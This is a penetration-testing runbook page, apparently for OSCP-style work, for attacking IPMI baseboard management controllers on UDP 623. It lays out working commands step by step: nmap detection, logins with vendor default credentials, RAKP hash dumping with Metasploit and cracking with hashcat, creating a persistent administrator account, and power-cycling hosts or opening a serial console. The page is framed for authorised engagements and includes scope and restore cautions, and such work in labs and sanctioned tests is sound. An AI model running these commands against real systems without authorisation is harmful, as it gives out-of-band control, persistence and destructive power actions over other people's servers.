> **Purpose:** IPMI is a management interface that sits below the operating system. A reachable BMC with a default credential can give you power control, console access, and sometimes a direct path to the host — even when the OS itself is fully patched. It is UDP, so a TCP-only pivot cannot reach it.

## Detect IPMI

### Step 01 — Probe the BMC on UDP 623

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo nmap -sU -p623 --script ipmi-version <TARGET_IP>
sudo nmap -sU -p623 -sV <TARGET_IP>
```

**Look for:** `623/udp open` and an `IPMI version` string in the script output.
**Decision:** open and reporting IPMI 2.0 → Step 02. `open|filtered` → resend the query from the pivot; UDP scans are unreliable.
**Next:** Step 02.
**Common mistake:** scanning UDP through a SOCKS proxy. SOCKS carries TCP only; run this from the pivot itself.
**Evidence:** the nmap UDP result and the reported BMC version.

## Anonymous access

### Step 02 — Test default credentials

**Priority:** Core · **Run on:** Kali · **Status:** Documented

**Prerequisites:** `ipmitool` is not installed on the audit host (`sudo apt install ipmitool`). The nmap probe needs no extra tooling.

```bash
ipmitool -I lanplus -H <TARGET_IP> -U ADMIN -P ADMIN chassis status
ipmitool -I lanplus -H <TARGET_IP> -U root -P calvin chassis status
ipmitool -I lanplus -H <TARGET_IP> -U admin -P password user list
```

**Look for:** a chassis status response, or a `user list` showing accounts and privilege levels.
**Decision:** a default pair works → Step 03. All rejected → try vendor defaults, or capture the RAKP hash in Step 04.
**Next:** Step 03 or Step 04.
**Common mistake:** using `-I lan` instead of `-I lanplus`. IPMI 2.0 needs `lanplus`; the old `lan` interface fails against most BMCs.
**Evidence:** the credential that worked and the account list it returned.

### Step 03 — Enumerate the BMC

**Priority:** Core · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a working IPMI credential from Step 02.

```bash
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' user list
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' chassis status
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' fru print
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' sel list
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' lan print 1
```

**Look for:** other accounts and their privilege levels, the hardware model, event-log entries, and the BMC network configuration.
**Decision:** an administrator-level account exists → Step 05 (add a user or change a password). Read-only access → use `fru` and `sel` for host detail and move on.
**Next:** Step 05.
**Common mistake:** assuming an account with `USER` privilege can do everything. User-level IPMI cannot change power state or accounts.
**Evidence:** the user list with privilege levels, plus the FRU and LAN output.

## Exploit

### Step 04 — Capture a RAKP hash

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the BMC answers IPMI 2.0 and you have no working credential. The capture tool is not part of the default install.

```bash
msfconsole -q -x 'use auxiliary/scanner/ipmi/ipmi_dumphashes; set RHOSTS <TARGET_IP>; run; exit'
hashcat -m 7300 <HASH_FILE> <WORDLIST>
```

**Look for:** a RAKP response hash for a valid username, then a cracked plaintext.
**Decision:** hash captured → crack it and return to Step 02. No hash for any name → the BMC may require IPMI 1.5 or a different transport.
**Next:** Step 02 with the recovered credential.
**Common mistake:** submitting the full RAKP message to hashcat. Extract only the hash fields in the format `-m 7300` expects.
**Evidence:** the captured hash (redacted) and the cracked credential.

### Step 05 — Create an account or reset one

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** an administrator-level IPMI credential. This changes target state; confirm scope first.

```bash
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' user set name 3 oscp
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' user set password 3 '<NEW_PASSWORD>'
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' user priv 3 4
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' user enable 3
ipmitool -I lanplus -H <TARGET_IP> -U oscp -P '<NEW_PASSWORD>' chassis status
```

**Look for:** a new account that authenticates at administrator privilege.
**Decision:** the account works → you now hold persistent BMC access. Denied → the account you have is not administrator level.
**Next:** Step 06.
**Common mistake:** leaving the new account behind. Remove it at the end of the engagement.
**Evidence:** the account id, the commands used, and the successful login.

### Step 06 — Power control and console

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** administrator-level IPMI access, and an explicit decision that a reboot is acceptable.

```bash
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' chassis power status
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' chassis power cycle
ipmitool -I lanplus -H <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' sol activate
```

**Look for:** the current power state, a successful cycle, and a serial console.
**Decision:** console access works → you can watch boot and interact with the loader. A power cycle is destructive → get approval before running it.
**Next:** proof capture, then restore power state.
**Common mistake:** power-cycling a production host. This is the most destructive action on the page; it needs explicit authorisation.
**Evidence:** the power status before and after, and the console transcript.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 623/udp open | Test defaults (Step 02) | Scan UDP through SOCKS |
| Default credential works | Enumerate users (Step 03) | Stop at `chassis status` |
| No credential | Capture a RAKP hash (Step 04) | Brute-force the BMC login blindly |
| Admin access | Add an account (Step 05) | Leave it behind afterwards |
| Console needed | `sol activate` (Step 06) | Power-cycle without approval |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Unable to establish IPMI v2 / RMCP+ session` | Wrong interface or cipher | Use `-I lanplus`; add `-C 3` for older BMCs |
| `RAKP 2 message indicates an error` | Wrong password | Confirm the account and privilege level |
| `Activate failed: Invalid Session ID` | Stale session | Reconnect; the BMC limits concurrent sessions |
| UDP scan finds nothing | Filtered or wrong subnet | Probe from the pivot on the same segment |

## Evidence

- The BMC version and the open UDP port.
- The account and privilege level that authenticated.
- The FRU/hardware detail and the LAN configuration.
- For the hash path: the captured hash (redacted) and the cracked credential.
- Any change to accounts or power state, with the restore action.

## References

- `man ipmitool`.
- HackTricks, IPMI pentesting: <https://book.hacktricks.wiki/en/network-services-pentesting/623-udp-ipmi.html>

## Verification note

Commands were adapted from the private lotus-vault field notes and from the previous `other-services` page. `ipmitool` is not installed on the audit host, so every `ipmitool` step is **Documented** and marked as environment dependent. No BMC was contacted. All state-changing steps are **Advanced** and must only run on an authorised lab target.
